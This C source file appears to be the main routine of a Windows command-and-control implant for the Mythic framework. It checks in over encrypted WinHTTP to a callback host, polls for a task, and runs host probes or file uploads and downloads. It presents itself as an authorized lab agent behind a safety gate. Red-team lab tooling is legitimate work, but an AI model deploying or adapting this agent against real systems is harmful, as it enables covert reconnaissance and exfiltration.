#include "conan/command.h"
#include "conan/crypto.h"
#include "conan/identity.h"
#include "conan/safety.h"
#include "conan/session.h"
#include "conan/task.h"
#include "conan/transport.h"
#include "conan_config.h"

#include <windows.h>

#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>

typedef enum conan_exit_code {
    CONAN_EXIT_OK = 0,
    CONAN_EXIT_SAFETY = 10,
    CONAN_EXIT_IDENTITY = 11,
    CONAN_EXIT_CRYPTO = 12,
    CONAN_EXIT_TRANSPORT = 13,
    CONAN_EXIT_PROTOCOL = 14,
    CONAN_EXIT_PROBE = 15,
    CONAN_EXIT_TRANSFER = 16
} conan_exit_code;

int main(void)
{
    conan_identity identity;
    conan_crypto crypto;
    conan_transport transport;
    conan_task task;
    uint8_t callback_uuid[CONAN_UUID_SIZE];
    uint8_t frame[CONAN_FRAME_HEADER_SIZE + CONAN_MAX_BODY];
    uint8_t response[CONAN_FRAME_HEADER_SIZE + CONAN_MAX_BODY];
    size_t frame_length = 0U;
    size_t response_length = 0U;
    uint32_t attempt;
    bool crypto_ready = false;
    bool transport_ready = false;
    bool command_success = false;
    int exit_code = CONAN_EXIT_PROTOCOL;

    ZeroMemory(&identity, sizeof(identity));
    ZeroMemory(&crypto, sizeof(crypto));
    ZeroMemory(&transport, sizeof(transport));
    ZeroMemory(&task, sizeof(task));
    ZeroMemory(callback_uuid, sizeof(callback_uuid));
    wprintf(L"Conan Transfer authorized laboratory agent\n");

    if (!conan_safety_validate(CONAN_MARKER_PATH, CONAN_MARKER_TOKEN,
                               CONAN_BUILT_UNIX, CONAN_EXPIRES_UNIX)) {
        fwprintf(stderr, L"Safety gate failed; no network request was made.\n");
        exit_code = CONAN_EXIT_SAFETY;
        goto cleanup;
    }
    if (!conan_identity_collect(&identity)) {
        fwprintf(stderr, L"Unable to collect required check-in identity.\n");
        exit_code = CONAN_EXIT_IDENTITY;
        goto cleanup;
    }
    if (!conan_crypto_init(&crypto, CONAN_AES_KEY)) {
        fwprintf(stderr, L"Unable to initialize Windows CNG.\n");
        exit_code = CONAN_EXIT_CRYPTO;
        goto cleanup;
    }
    crypto_ready = true;
    if (!conan_transport_init(&transport, &crypto, CONAN_CALLBACK_HOST,
                              (INTERNET_PORT)CONAN_CALLBACK_PORT,
                              CONAN_CALLBACK_PATH, CONAN_USER_AGENT,
                              CONAN_CALLBACK_TLS != 0)) {
        fwprintf(stderr, L"Unable to initialize WinHTTP.\n");
        exit_code = CONAN_EXIT_TRANSPORT;
        goto cleanup;
    }
    transport_ready = true;

    if (!conan_session_build_checkin(&identity, frame, sizeof(frame),
                                     &frame_length) ||
        !conan_transport_exchange(&transport, CONAN_PAYLOAD_UUID,
                                  frame, frame_length, response, sizeof(response),
                                  &response_length) ||
        !conan_session_parse_checkin(response, response_length,
                                     callback_uuid)) {
        fwprintf(stderr, L"Check-in failed.\n");
        exit_code = CONAN_EXIT_TRANSPORT;
        goto cleanup;
    }
    wprintf(L"Check-in accepted; waiting for at most one bounded task.\n");

    for (attempt = 0U; attempt < CONAN_POLL_ATTEMPTS; ++attempt) {
        if (!conan_session_build_task_request(frame, sizeof(frame),
                                              &frame_length) ||
            !conan_transport_exchange(&transport, callback_uuid,
                                      frame, frame_length, response,
                                      sizeof(response), &response_length) ||
            !conan_session_parse_task_response(response, response_length,
                                               &task)) {
            fwprintf(stderr, L"Task request failed.\n");
            exit_code = CONAN_EXIT_TRANSPORT;
            goto cleanup;
        }
        if (task.present) {
            break;
        }
        if (attempt + 1U < CONAN_POLL_ATTEMPTS) {
            Sleep(CONAN_POLL_INTERVAL_MS);
        }
    }
    if (!task.present) {
        wprintf(L"No task received within the bounded polling window; exiting.\n");
        exit_code = CONAN_EXIT_OK;
        goto cleanup;
    }

    if (task.command == CONAN_COMMAND_ENVIRONMENT_PROBE) {
        command_success = conan_command_execute_probe(
            &transport, callback_uuid, &task, frame, response);
        exit_code = command_success ? CONAN_EXIT_OK : CONAN_EXIT_PROBE;
    } else if (task.command == CONAN_COMMAND_LAB_DOWNLOAD) {
        command_success = conan_command_execute_download(
            &transport, callback_uuid, &task, frame, response);
        exit_code = command_success ? CONAN_EXIT_OK : CONAN_EXIT_TRANSFER;
    } else if (task.command == CONAN_COMMAND_LAB_UPLOAD) {
        command_success = conan_command_execute_upload(
            &transport, callback_uuid, &task, frame, response);
        exit_code = command_success ? CONAN_EXIT_OK : CONAN_EXIT_TRANSFER;
    }
    if (command_success) {
        wprintf(L"Task completed; exiting without persistence or execution.\n");
    } else {
        fwprintf(stderr,
                 L"Task failed; see the Mythic result and laboratory audit log.\n");
    }

cleanup:
    if (transport_ready) {
        conan_transport_destroy(&transport);
    }
    if (crypto_ready) {
        conan_crypto_destroy(&crypto);
    }
    SecureZeroMemory(&identity, sizeof(identity));
    SecureZeroMemory(&task, sizeof(task));
    SecureZeroMemory(callback_uuid, sizeof(callback_uuid));
    SecureZeroMemory(frame, sizeof(frame));
    SecureZeroMemory(response, sizeof(response));
    return exit_code;
}
